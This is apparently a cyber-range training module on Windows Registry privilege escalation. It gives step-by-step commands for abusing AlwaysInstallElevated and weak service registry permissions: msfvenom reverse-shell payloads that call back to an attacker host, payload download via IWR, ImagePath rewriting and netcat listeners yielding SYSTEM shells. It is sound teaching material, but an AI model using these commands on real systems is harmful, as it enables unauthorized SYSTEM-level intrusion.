## **INTRODUCTION**

The Windows Registry serves as the central hierarchical database for configuration settings, defining how the operating system and installed applications function. For security professionals, understanding the Registry's structure is critical, as it often harbors misconfigurations—such as insecure file permissions or dangerous group policies—that allow for privilege escalation. This module focuses on identifying and exploiting specific vulnerabilities, including **AlwaysInstallElevated** and **Weak Registry Permissions**. By utilizing tools such as PowerShell and WinPEAS, you will learn to detect these flaws and leverage them to elevate privileges from a standard user to NT AUTHORITY\SYSTEM.

### **Structure and Organization**

The Registry is organized logically to separate user-specific data from system-wide configurations. Understanding this hierarchy is essential for locating vulnerable keys.

- **Hives**: The Registry is divided into sections known as hives. Each hive acts as a root folder containing keys, subkeys, and values. Primary hives include:
    
    - **(HKCR) HKEY_CLASSES_ROOT**: Contains file association and object linking information.
        
    - **(HKCU) HKEY_CURRENT_USER**: Stores settings specific to the currently logged-in user.
        
    - **(HKLM) HKEY_LOCAL_MACHINE**: Holds global configuration settings for the local computer.
        
    - **(HKU) HKEY_USERS**: Stores configuration data for all user profiles loaded on the machine.
        
    - **(HKCC) HKEY_CURRENT_CONFIG**: Contains details about the hardware profile used during system startup.
        
- **Keys and Subkeys**: Function similarly to folders and subfolders within the filesystem.
    
- **Values**: The actual data stored within keys, consisting of Name, Type, and Data.
    

> |   |   |
> |---|---|
> ||**Key Point: HKLM vs HKCU Impact**|
> 
> Exploits targeting **HKLM (Local Machine)** are generally more valuable than HKCU because they affect the entire system and often run with higher privileges (SYSTEM), whereas HKCU only affects the current user.

See below a registry image that shows an example of hives, keys & subkeys, and values.

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/07edd36e_registry.png)

### **Functions and Usage**

The Registry dictates system behavior. Modifications here can alter startup processes, security policies, and service execution.

- **System Configuration**: Stores driver details, services, and security protocols (HKLM).
    
- **User Profiles**: Manages individual environment settings (HKCU).
    
- **Application Settings**: Maintains licensing and configuration for installed software.
    

## LAB ACCESS GUIDELINES

To support the completion of this scenario, you are provided with a Kali VM for offensive operations and a target Windows machine.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.50|kali|password|
|Windows|192.168.125.100|Devin|password_Dev1|

For VPN access steps see the Rules section.

## **Privilege Escalation - AlwaysInstallElevated**

The `AlwaysInstallElevated` policy setting is a significant security risk when enabled, as it directs the Windows Installer to execute MSI packages with elevated (SYSTEM) privileges, regardless of the current user's permission level. This misconfiguration allows an attacker to bypass standard access controls by crafting a malicious MSI file.

> |   |   |
> |---|---|
> ||**Easy to Confuse: Policy Scope**|
> 
> For this exploit to work effectively, the setting must be enabled in **both** the Local Machine (HKLM) and Current User (HKCU) hives. If it is only enabled in one, the exploit may fail.

### **Enumeration**

First, go to the Windows machine and open the Powershell.

Let's see the user privileges with this command:

```
whoami /all
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/423347fb_simpleuser.png)

As we see our user `Devin` is a normal user with medium level mandatory.

**NOTE:** Other commands to use to see what group the user is part of: `net localgroup Administrators`, `net user Devin`. If it is a normal user, the user should not be part of any Administrators groups.

The vulnerability arises when the `AlwaysInstallElevated` registry key is configured with a value of `1`. We are going to enumerate it with these 2 query commands manually:

```
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/9eaf2ac1_manualenumeration.png)

We can see `0x1` which means it is equal to `1` (true). Meaning the policy is enabled.  
  
We can also utilize WinPEAS to enumerate the host for all possible privilege escalation opportunities.

Navigate to `.\Desktop\Tool-PrivEsc` and use `winpeas` for manual enumeration using the below command:

```
.\winPEasx64.exe systeminfo
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/8b2ce462_autoenumeration.png)

  
From the above results, we can also see that the registry values are enabled.

### **Payload Creation and Exploitation**

To exploit this, we must first create a malicious file using msfvenom in the Kali machine. Switch to the Kali machine with the provided credentials.

```
msfvenom -p windows/x64/shell_reverse_tcp lhost=192.168.125.200 lport=1234 -f msi > payload.msi
```

> |   |   |
> |---|---|
> ||**Watch out for this: File Format Matters**|
> 
> Ensure you specify the format `-f msi`. Standard `.exe` payloads will not trigger the Windows Installer elevation mechanism required for this exploit.

Then host the payload file to transfer it to the Windows machine by creating an http server below.

```
python -m http.server
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/d8548a12_createpayload.png)

Switch back to Windows to use powershell and download the payload locally.

```
IWR -Uri http://192.168.125.200:8000/payload.msi -OutFile payload.msi
```

Back on the Kali machine use the below commands to open a netcat listener in a new terminal:

```
nc -nvlp 1234
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/eeeda4f9_2024-05-29_19-30.png)

Next, we need to execute the `.msi` payload file on the PowerShell window.

```
msiexec /quiet /qn /i C:\Users\Devin\Desktop\Tool-PrivEsc\payload.msi
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/eeeda4f9_2024-05-29_19-30.png)

We successfully get an elevated netcat reverse shell on our Kali listener:

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/e3fe4619_gotshell.png)

We got `NT authority\system` which means we successfully escalated privileges from simple user to admin.

> |   |   |
> |---|---|
> ||**Reflection Point:** Why does executing the MSI file result in a SYSTEM shell even though we ran it as the user Devin?|

_Model Answer: The "AlwaysInstallElevated" policy instructs the Windows Installer service to run MSI packages with elevated privileges (SYSTEM), overriding the context of the user who initiated the installation._

## **Privilege Escalation - Weak Registry Permissions**

Having demonstrated how broad policy settings can be abused, we now turn to specific object-level vulnerabilities. Weak registry permissions occur when Access Control Lists (ACLs) on critical keys are overly permissive, granting unauthorized users the ability to modify service configurations.

### **Enumeration of Services**

- Let's start enumerate it using the WinPeas tool.
    

```
.\winPEASx64.exe -serviceinfo
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/43f84c56_checkauto.png)

We managed to discover that `HKLM\system\currentcontrolset\services\Custom Service CS` registry path has full control for users without admin privileges.

- We can also enumerate manually by:
    

```
Get-Acl -Path "HKLM:\SYSTEM\CurrentControlSet\Services\Custom Service CS" | fl
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/c3ab51d3_checkmanually.png)

- Let's check the image path of the service `Custom Service CS`:
    

```
 reg query "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Custom Service CS"
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/82af7e2b_checkimagepath.png)

After further enumeration, it shows that we have permission to start `csService.exe`.

> |   |   |
> |---|---|
> ||**Key Point: ImagePath Manipulation**|
> 
> The "ImagePath" value dictates which executable the service runs. By pointing this to our own payload, we force the service to execute our code instead of the legitimate program when it starts.

### **Execution**

- Now switch to Kali machine and use msfvenom again to create the malicious `.exe` payload. Then open the HTTP Python server to host the payload for transferring malicious payload to the victim's machine:
    

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.125.200 LPORT=1234 -f exe > csService.exe


python -m http.server
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/0b0ec738_createexepayload.png)

- Next, on another terminal open a netcat listener in your :
    

```
nc -lvp 1234
```

- Switch to Windows machine to download the hosted .exe payload using the `IWR` PowerShell module. After that change the image path of the service with the `reg add` command.
    

> |   |   |
> |---|---|
> ||**Watch out for this: Overwriting Registry Keys**|
> 
> When using `reg add` with the `/f` flag, you are forcing an overwrite. Ensure the syntax matches the target key type (REG_EXPAND_SZ) to avoid corrupting the service entry.

```
iwr -Uri http://192.168.125.200:8000/csService.exe -Outfile C:\Windows\Tasks\csService.exe

reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Custom Service CS" /t REG_EXPAND_SZ /v ImagePath /d "C:\Windows\Tasks\csService.exe" /f
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/7da37808_changeimagepath.png)

- Open a new cmd to start the `Custom Service CS` service with the below command:
    

```
sc start "Custom Service CS"
```

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/4a4c88bc_startservice.png)

Now quick go back to the listener we opened in Kali machine.

![](https://cdn.cyberranges.com/public/user/664c5d232fd877001bcae111/3eb6bbb4_secondshell.png)

We got NT authority\system. We managed to bypass it again.

> |   |   |
> |---|---|
> ||**Reflection Point:** Why is a service restart (via `sc start` or a system reboot) necessary after modifying the registry key?|

_Model Answer: Registry changes to service configurations are not applied in real-time to currently running processes. The Service Control Manager must read the new configuration, which happens during the service start-up sequence._

## **CONCLUSION**

In this module, we successfully demonstrated how to abuse Registry vulnerabilities to achieve privilege escalation. You have learned to identify the **AlwaysInstallElevated** policy to run malicious MSI installers and detected **Weak Registry Permissions** to modify service image paths. Mastering these techniques allows you to better audit systems for misconfigurations and understand the mechanisms attackers use to gain persistence and SYSTEM-level access. Proceed to the assessment to validate your understanding of these critical concepts.